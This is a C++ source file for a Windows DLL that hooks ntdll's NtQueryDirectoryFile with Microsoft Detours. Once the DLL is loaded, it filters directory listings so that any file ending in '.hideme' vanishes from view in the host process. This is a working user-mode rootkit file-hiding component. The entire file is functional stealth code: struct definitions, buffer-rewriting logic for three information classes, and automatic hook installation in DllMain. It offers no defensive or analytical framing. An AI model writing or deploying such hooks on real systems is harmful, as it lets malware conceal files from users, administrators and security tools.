// DllMain.cpp : hook NtQueryDirectoryFile to hide files ending with ".hideme"

#include <windows.h>
#include <winternl.h>      // For NTSTATUS, IO_STATUS_BLOCK, FILE_INFORMATION_CLASS, UNICODE_STRING, etc
#include "detours.h"
#include <string.h>        // For memmove
#include <wchar.h>         // For _wcsnicmp

// FILE_INFORMATION_CLASS constants (from winternl.h)
constexpr int FILE_DIRECTORY_INFORMATION = 1;
constexpr int FILE_FULL_DIRECTORY_INFORMATION = 2;
constexpr int FILE_BOTH_DIRECTORY_INFORMATION = 3;
constexpr int FILE_ID_BOTH_DIRECTORY_INFORMATION = 37;

// Define missing directory info structs (from MSDN or Windows SDK)

// From Microsoft docs: FILE_FULL_DIR_INFORMATION
typedef struct _FILE_FULL_DIR_INFORMATION {
    ULONG NextEntryOffset;
    ULONG FileIndex;
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    LARGE_INTEGER EndOfFile;
    LARGE_INTEGER AllocationSize;
    ULONG FileAttributes;
    ULONG FileNameLength;
    WCHAR FileName[1];
} FILE_FULL_DIR_INFORMATION, * PFILE_FULL_DIR_INFORMATION;

// FILE_BOTH_DIR_INFORMATION
typedef struct _FILE_BOTH_DIR_INFORMATION {
    ULONG NextEntryOffset;
    ULONG FileIndex;
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    LARGE_INTEGER EndOfFile;
    LARGE_INTEGER AllocationSize;
    ULONG FileAttributes;
    ULONG FileNameLength;
    ULONG EaSize;
    UCHAR ShortNameLength;
    WCHAR ShortName[12];
    WCHAR FileName[1];
} FILE_BOTH_DIR_INFORMATION, * PFILE_BOTH_DIR_INFORMATION;

// FILE_ID_BOTH_DIR_INFORMATION
typedef struct _FILE_ID_BOTH_DIR_INFORMATION {
    ULONG NextEntryOffset;
    ULONG FileIndex;
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    LARGE_INTEGER EndOfFile;
    LARGE_INTEGER AllocationSize;
    ULONG FileAttributes;
    ULONG FileNameLength;
    ULONG EaSize;
    UCHAR ShortNameLength;
    WCHAR ShortName[12];
    LARGE_INTEGER FileId;
    WCHAR FileName[1];
} FILE_ID_BOTH_DIR_INFORMATION, * PFILE_ID_BOTH_DIR_INFORMATION;

// Function pointer type for NtQueryDirectoryFile
typedef NTSTATUS(NTAPI* NtQueryDirectoryFile_t)(
    HANDLE FileHandle,
    HANDLE Event OPTIONAL,
    PVOID ApcRoutine OPTIONAL,
    PVOID ApcContext OPTIONAL,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID FileInformation,
    ULONG Length,
    FILE_INFORMATION_CLASS FileInformationClass,
    BOOLEAN ReturnSingleEntry,
    PUNICODE_STRING FileName OPTIONAL,
    BOOLEAN RestartScan);

static NtQueryDirectoryFile_t originalNtQueryDirectoryFile = nullptr;

// Check if file name ends with ".hideme" (case-insensitive)
bool EndsWithHidemeUnicode(const WCHAR* filename, ULONG lengthInBytes) {
    const WCHAR suffix[] = L".hideme";
    const size_t suffix_len = sizeof(suffix) / sizeof(WCHAR) - 1; // exclude null terminator

    size_t length = lengthInBytes / sizeof(WCHAR);
    if (length < suffix_len)
        return false;

    return _wcsnicmp(filename + length - suffix_len, suffix, suffix_len) == 0;
}

NTSTATUS NTAPI Hooked_NtQueryDirectoryFile(
    HANDLE FileHandle,
    HANDLE Event OPTIONAL,
    PVOID ApcRoutine OPTIONAL,
    PVOID ApcContext OPTIONAL,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID FileInformation,
    ULONG Length,
    FILE_INFORMATION_CLASS FileInformationClass,
    BOOLEAN ReturnSingleEntry,
    PUNICODE_STRING FileName OPTIONAL,
    BOOLEAN RestartScan)
{
    NTSTATUS status = originalNtQueryDirectoryFile(
        FileHandle, Event, ApcRoutine, ApcContext, IoStatusBlock,
        FileInformation, Length, FileInformationClass,
        ReturnSingleEntry, FileName, RestartScan);

    if (status == 0 /* STATUS_SUCCESS */ && FileInformation != nullptr) {
        BYTE* basePtr = (BYTE*)FileInformation;
        BYTE* currPtr = basePtr;
        BYTE* prevPtr = nullptr;

        switch (FileInformationClass) {
        case FILE_FULL_DIRECTORY_INFORMATION: {
            while (true) {
                auto pInfo = (FILE_FULL_DIR_INFORMATION*)currPtr;
                if (EndsWithHidemeUnicode(pInfo->FileName, pInfo->FileNameLength)) {
                    if (pInfo->NextEntryOffset == 0) {
                        if (prevPtr) {
                            ((FILE_FULL_DIR_INFORMATION*)prevPtr)->NextEntryOffset = 0;
                        }
                        else {
                            status = 0x80000006; // STATUS_NO_MORE_FILES
                        }
                        break;
                    }
                    else {
                        if (prevPtr) {
                            ((FILE_FULL_DIR_INFORMATION*)prevPtr)->NextEntryOffset += pInfo->NextEntryOffset;
                        }
                        else {
                            BYTE* nextEntryPtr = currPtr + pInfo->NextEntryOffset;
                            ULONG remaining = Length - (ULONG)(nextEntryPtr - basePtr);
                            memmove(basePtr, nextEntryPtr, remaining);
                            currPtr = basePtr;
                            continue;
                        }
                    }
                }
                else {
                    prevPtr = currPtr;
                }

                if (pInfo->NextEntryOffset == 0)
                    break;

                currPtr += pInfo->NextEntryOffset;
            }
            break;
        }
        case FILE_BOTH_DIRECTORY_INFORMATION: {
            while (true) {
                auto pInfo = (FILE_BOTH_DIR_INFORMATION*)currPtr;
                if (EndsWithHidemeUnicode(pInfo->FileName, pInfo->FileNameLength)) {
                    if (pInfo->NextEntryOffset == 0) {
                        if (prevPtr) {
                            ((FILE_BOTH_DIR_INFORMATION*)prevPtr)->NextEntryOffset = 0;
                        }
                        else {
                            status = 0x80000006; // STATUS_NO_MORE_FILES
                        }
                        break;
                    }
                    else {
                        if (prevPtr) {
                            ((FILE_BOTH_DIR_INFORMATION*)prevPtr)->NextEntryOffset += pInfo->NextEntryOffset;
                        }
                        else {
                            BYTE* nextEntryPtr = currPtr + pInfo->NextEntryOffset;
                            ULONG remaining = Length - (ULONG)(nextEntryPtr - basePtr);
                            memmove(basePtr, nextEntryPtr, remaining);
                            currPtr = basePtr;
                            continue;
                        }
                    }
                }
                else {
                    prevPtr = currPtr;
                }

                if (pInfo->NextEntryOffset == 0)
                    break;

                currPtr += pInfo->NextEntryOffset;
            }
            break;
        }
        case FILE_ID_BOTH_DIRECTORY_INFORMATION: {
            auto current = (FILE_ID_BOTH_DIR_INFORMATION*)currPtr;
            auto prev = (FILE_ID_BOTH_DIR_INFORMATION*)nullptr;

            while (true) {
                if (EndsWithHidemeUnicode(current->FileName, current->FileNameLength)) {
                    if (current->NextEntryOffset == 0) {
                        if (prev) {
                            prev->NextEntryOffset = 0;
                        }
                        else {
                            status = 0x80000006; // STATUS_NO_MORE_FILES
                        }
                        break;
                    }
                    else {
                        if (prev) {
                            prev->NextEntryOffset += current->NextEntryOffset;
                        }
                        else {
                            BYTE* nextEntryPtr = (BYTE*)current + current->NextEntryOffset;
                            ULONG remaining = Length - (ULONG)(nextEntryPtr - basePtr);
                            memmove(basePtr, nextEntryPtr, remaining);
                            current = (FILE_ID_BOTH_DIR_INFORMATION*)basePtr;
                            continue;
                        }
                    }
                }
                else {
                    prev = current;
                }

                if (current->NextEntryOffset == 0)
                    break;

                current = (FILE_ID_BOTH_DIR_INFORMATION*)((BYTE*)current + current->NextEntryOffset);
            }
            break;
        }
        default:
            // no handling for other types
            break;
        }
    }

    return status;
}

void AttachHook()
{
    HMODULE hNtDll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtDll) {
        MessageBoxW(nullptr, L"Failed to get ntdll.dll module handle!", L"Error", MB_ICONERROR);
        return;
    }

    originalNtQueryDirectoryFile = (NtQueryDirectoryFile_t)GetProcAddress(hNtDll, "NtQueryDirectoryFile");
    if (!originalNtQueryDirectoryFile) {
        MessageBoxW(nullptr, L"Failed to get NtQueryDirectoryFile address!", L"Error", MB_ICONERROR);
        return;
    }

    DetourRestoreAfterWith();

    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());
    DetourAttach(&(PVOID&)originalNtQueryDirectoryFile, Hooked_NtQueryDirectoryFile);
    DetourTransactionCommit();
}

void DetachHook()
{
    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());
    DetourDetach(&(PVOID&)originalNtQueryDirectoryFile, Hooked_NtQueryDirectoryFile);
    DetourTransactionCommit();
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
    switch (fdwReason)
    {
    case DLL_PROCESS_ATTACH:
        AttachHook();
        break;
    case DLL_PROCESS_DETACH:
        DetachHook();
        break;
    }
    return TRUE;
}
